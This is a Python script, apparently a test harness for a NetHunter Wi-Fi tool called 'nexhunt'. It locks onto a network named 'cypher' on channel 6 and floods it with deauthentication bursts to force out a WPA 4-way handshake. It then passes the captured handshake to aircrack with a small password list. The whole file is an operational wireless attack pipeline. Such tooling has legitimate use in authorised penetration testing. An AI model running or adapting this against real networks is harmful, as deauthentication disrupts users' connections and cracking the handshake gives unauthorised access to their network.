import os, glob, time, tempfile, shutil
from importlib.machinery import SourceFileLoader
nx = SourceFileLoader("nexhunt", "/usr/local/bin/nexhunt").load_module()

REPORT = "/sdcard/nethunter/cypher-test.txt"
lines = []
def out(s=""):
    print(s); lines.append(str(s))
def flush():
    try: open(REPORT, "w").write("\n".join(lines) + "\n")
    except OSError: pass
def dump_pids():
    r=[]
    for p in os.listdir("/proc"):
        if p.isdigit():
            try:
                if open("/proc/%s/comm"%p).read().strip()=="tcpdump": r.append(p)
            except OSError: pass
    return r or "none"

nx._apply_phone_timezone()
out("=== cypher targeted ch6  %s ===" % time.strftime("%Y-%m-%d %H:%M:%S %Z"))
nx.monitor_on()

# Force ch6 and CONFIRM the radio actually tuned by looking for beacons there.
target = None
for attempt in range(1, 5):
    nx.ensure_monitor(6)
    scratch = tempfile.mkdtemp(prefix="nexhunt_chk_")
    rt = nx.grab(6, 3, scratch)
    aps = nx.parse_aps(nx._tshark(rt, "wlan.fc.type_subtype==0x0008",
                                  nx.TSHARK_AP_FIELDS)) if rt else {}
    shutil.rmtree(scratch, ignore_errors=True)
    ssids = sorted(set((i.get("ssid") or "?") for i in aps.values()))
    out("attempt %d: ch6 sees %d APs %s" % (attempt, len(aps), ssids))
    for b, i in aps.items():
        if "cypher" in (i.get("ssid") or "").lower():
            target = {"bssid": b, "channel": 6, "ssid": i["ssid"]}
            break
    if target:
        break
    time.sleep(1)
flush()

if not target:
    out("could not tune to ch6 / cypher not seen (5GHz assoc lock). Stopping.")
    nx.restore_wifi(); flush(); raise SystemExit(0)

out("cypher on ch6: bssid=%s" % target["bssid"])
out("\ncapturing handshake (deauth up to 60s)...")
t0 = time.time()
pcap = nx.capture_handshake(target, timeout_s=60, deauth_burst=24)
dt = int(time.time() - t0)
if pcap and os.path.exists(pcap):
    out("CAPTURED 4-way in %ds -> %s (%d bytes)" % (dt, pcap, os.path.getsize(pcap)))
    nx.log_event("handshake", "saved", channel=6, path=pcap)
else:
    out("no 4-way in %ds" % dt)
    nx.log_event("handshake", "none", channel=6)
out("tcpdump lingering: %s | scratch leaks: %s" %
    (dump_pids(), glob.glob("/tmp/nexhunt_hs_*") or "none"))
flush()

if pcap and os.path.exists(pcap):
    out("\ncrack pipeline...")
    wl = "/root/_wl.txt"
    open(wl, "w").write("\n".join(["password","12345678","cypher123","testtest","hunter2"])+"\n")
    key = nx.crack(pcap, wl)
    out("aircrack ran; key: %s" % (repr(key) if key else "not in tiny list (pipeline OK)"))
    nx.log_event("crack", "key" if key else "nokey", path=pcap)
    os.remove(wl); flush()

out("\nrestoring wifi...")
r = nx.restore_wifi()
out("restore: %s" % " -> ".join(r["states"]))
out("=== done ===")
flush()
